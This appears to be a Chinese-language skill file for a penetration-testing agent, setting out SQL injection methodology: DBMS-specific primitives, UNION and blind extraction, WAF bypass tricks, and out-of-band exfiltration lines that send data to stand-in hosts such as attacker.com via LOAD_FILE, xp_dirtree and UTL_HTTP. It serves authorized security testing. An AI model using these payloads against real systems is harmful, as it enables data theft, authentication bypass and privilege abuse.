---
name: sql-injection
description: SQL 注入测试，涵盖联合查询、盲注、基于错误和 ORM 绕过技术
---

# SQL Injection

SQL 注入是最持久且影响最严重的漏洞类别之一。现代利用技术聚焦于解析器差异、ORM/查询构建器边界、JSON/XML/CTE/JSONB 表面、带外数据窃取以及微妙的盲注入通道。将对 SQL 的每次字符串拼接视为可疑。

## 攻击面

**数据库**
- 经典关系型：MySQL/MariaDB、PostgreSQL、MSSQL、Oracle
- 较新表面：JSON/JSONB 运算符、全文搜索、地理空间、窗口函数、CTE、Lateral 连接

**集成路径**
- ORM、查询构建器、存储过程
- 搜索服务器、报表/导出器

**输入位置**
- 路径/查询/请求体/请求头/Cookie
- 混合编码（URL、JSON、XML、multipart）
- 标识符 vs 值：表/列名（需要引号/转义）vs 字面量（引号/CAST 要求）
- 查询构建器：`whereRaw`/`orderByRaw`、ORM 中的字符串模板
- JSON 强制类型转换或数组包含运算符
- 批量/批处理端点和直接嵌入过滤器的报表生成器

## Detection Channels

**基于错误**
- 触发类型/约束/解析器错误，泄露堆栈/版本/路径

**基于布尔**
- 发送仅在谓词真值上不同的成对请求
- 比较状态/响应体/长度/ETag 差异

**基于时间**
- `SLEEP`/`pg_sleep`/`WAITFOR`
- 使用子查询门控以避免全局延迟噪声

**带外（OAST）**
- 通过数据库特定原语实现 DNS/HTTP 回调

## DBMS 原语

### MySQL

- 版本/用户/数据库：`@@version`、`database()`、`user()`、`current_user()`
- 基于错误：`extractvalue()`/`updatexml()`（较旧版本）、JSON 函数用于错误塑造
- 文件 IO：`LOAD_FILE()`、`SELECT ... INTO DUMPFILE/OUTFILE`（需要 FILE 权限、secure_file_priv）
- OOB/DNS：`LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`
- 时间：`SLEEP(n)`、`BENCHMARK`
- JSON：`JSON_EXTRACT`/`JSON_SEARCH` 配合构造的路径；GIS 函数有时会泄露

### PostgreSQL

- 版本/用户/数据库：`version()`、`current_user`、`current_database()`
- 基于错误：通过不支持的转换或除零引发异常；xml2 中的 `xpath()` 错误
- OOB：`COPY (program ...)` 或 dblink/foreign data wrappers（启用时）；http 扩展
- 时间：`pg_sleep(n)`
- 文件：`COPY table TO/FROM '/path'`（需要超级用户）、`lo_import`/`lo_export`
- JSON/JSONB：运算符 `->`、`->>`、`@>`、`?|` 配合 lateral/CTE 进行盲提取

### MSSQL

- 版本/数据库/用户：`@@version`、`db_name()`、`system_user`、`user_name()`
- OOB/DNS：`xp_dirtree`、`xp_fileexist`；通过 OLE 自动化实现 HTTP（`sp_OACreate`，启用时）
- 执行：`xp_cmdshell`（通常禁用）、`OPENROWSET`/`OPENDATASOURCE`
- 时间：`WAITFOR DELAY '0:0:5'`；重型函数产生可测量的延迟
- 基于错误：convert/parse、除零、`FOR XML PATH` 泄露

### Oracle

- 版本/数据库/用户：来自 `v$version` 的 banner、`ora_database_name`、`user`
- OOB：`UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE`（依赖权限）
- 时间：`dbms_lock.sleep(n)`
- 基于错误：`to_number`/`to_date` 转换、`XMLType`
- 文件：`UTL_FILE` 配合目录对象（需特权）

## 关键漏洞

### UNION 型数据提取

- 通过 `ORDER BY n` 和 `UNION SELECT null,...` 确定列数和类型
- 使用 `CAST`/`CONVERT` 对齐类型；强制转换为 text/json 以便渲染
- 当 UNION 被过滤时，切换到基于错误或盲注入通道

### 盲注入数据提取

- 使用 `SUBSTRING`/`ASCII`、`LEFT`/`RIGHT` 或 JSON/数组运算符在单比特谓词上进行分支
- 在字符空间上使用二分搜索以减少请求数
- 对输出进行编码（hex/base64）以标准化
- 在子查询内部设置延迟门控以减少噪声：`AND (SELECT CASE WHEN (predicate) THEN pg_sleep(0.5) ELSE 0 END)`

### 带外

- 优先使用 OAST 以最小化噪声并绕过严格的响应路径
- 将数据嵌入 DNS 标签或 HTTP 查询参数
- MSSQL：`xp_dirtree \\\\<data>.attacker.tld\\a`
- Oracle：`UTL_HTTP.REQUEST('http://<data>.attacker')`
- MySQL：`LOAD_FILE` 配合 UNC 路径

### 写入原语

- 认证绕过：将基于 OR 的真值恒等或子查询注入登录检查
- 权限变更：当 UPDATE 可注入时修改 role/plan/feature 标志
- 文件写入：`INTO OUTFILE`/`DUMPFILE`、`COPY TO`、`xp_cmdshell` 重定向
- 作业/过程滥用：当权限允许时调度任务或创建过程/函数

### ORM 和查询构建器

- 危险 API：`whereRaw`/`orderByRaw`、将字符串插值到 LIKE/IN/ORDER 子句
- 通过标识符引用（表/列名）注入，当用户输入被插值到标识符中时
- ORM 暴露的 JSON 包含运算符（例如 PostgreSQL 中的 `@>`）配合原始片段
- 参数不匹配：部分参数化，其中运算符或列表保持未绑定（`IN (...)`）

### 非常见上下文

- ORDER BY/GROUP BY/HAVING 配合 `CASE WHEN` 实现布尔通道
- LIMIT/OFFSET：注入到 OFFSET 以产生可测量的时序或页面形态
- 全文搜索辅助：`MATCH AGAINST`、`to_tsvector`/`to_tsquery` 配合载荷混合
- XML/JSON 函数：通过畸形文档/路径生成错误

## 绕过技巧

**空白/间距**
- `/**/`、`/**/!00000`、注释、换行符、制表符
- `0xe3 0x80 0x80`（全角空格）

**关键字拆分**
- `UN/**/ION`、`U%4eION`、反引号/引号、大小写折叠

**数字技巧**
- 科学记数法、有符号/无符号、十六进制（`0x61646d696e`）

**编码**
- 双重 URL 编码、混合 Unicode 规范化（NFKC/NFD）
- `char()`/`CONCAT_ws` 构建令牌

**子句重定位**
- 子查询、派生表、CTE（`WITH`）、Lateral 连接以隐藏载荷形态

## 测试方法

1. **识别查询形态** - SELECT/INSERT/UPDATE/DELETE，WHERE/ORDER/GROUP/LIMIT/OFFSET 的存在
2. **确定输入影响** - 用户输入在标识符中还是值中
3. **确认注入类别** - 反射错误、布尔差异、时序或带外回调
4. **选择最安静的验证通道** - 优先基于错误或布尔，而非噪声较大的基于时间
5. **建立数据提取通道** - UNION（如果可见）、基于错误、布尔位提取、基于时间或 OAST/DNS
6. **转向元数据** - 版本、当前用户、数据库名称
7. **瞄准高价值表** - 认证绕过、角色变更、文件系统访问（如果可行）

## 验证

1. 展示一个可靠的验证通道（错误/布尔/时间/OAST），并通过切换谓词证明可控
2. 使用已建立的通道提取可验证的元数据（版本、当前用户、数据库名称）
3. 在法律范围内检索或修改非平凡目标（表行、角色标志）
4. 提供仅在注入片段上不同的可复现请求
5. 在适用情况下，证明深度防御绕过（WAF 开启，仍可通过变体利用）

## 误报

- 与 SQL 解析或约束无关的通用错误
- 由模板而非谓词真值导致的静态响应大小
- 与注入函数调用无关的网络/CPU 人为延迟
- 经代码审查验证的参数化查询，无字符串拼接

## 影响

- 直接数据窃取和隐私/合规暴露
- 通过操纵谓词绕过认证和授权
- 服务端文件访问或命令执行（取决于平台/权限）
- 通过修改数据、作业或过程产生持久的供应链影响

## 专业建议

1. 首先选择最安静的可靠验证通道；避免使用噪声大的长延迟
2. 对响应进行标准化（长度/ETag/摘要）以减少比较时的方差
3. 瞄准元数据，然后直接跳转到业务关键表；最小化横向噪声
4. 当 UNION 失败时，切换到基于错误或盲位提取；在可用时优先使用 OAST
5. 将 ORM 视为薄包装层：原始片段经常漏过；审计 `whereRaw`/`orderByRaw`
6. 使用 CTE/派生表来走私表达式，当过滤器直接阻止 SELECT 时
7. 利用 PostgreSQL 中的 JSON/JSONB 运算符和 MySQL 中的 JSON 函数作为侧信道
8. 保持载荷可移植；为函数和类型维护 DBMS 特定的字典
9. 使用负面测试和代码审查验证缓解措施；正确参数化运算符/列表
10. 记录确切的查询形态；防御措施必须匹配查询的实际构建方式，而非假设

## 总结

现代 SQL 注入在授权和查询构建偏离假设的地方获得成功。在所有地方绑定参数，避免动态标识符，并在用户输入与 SQL 相遇的确切边界进行验证。
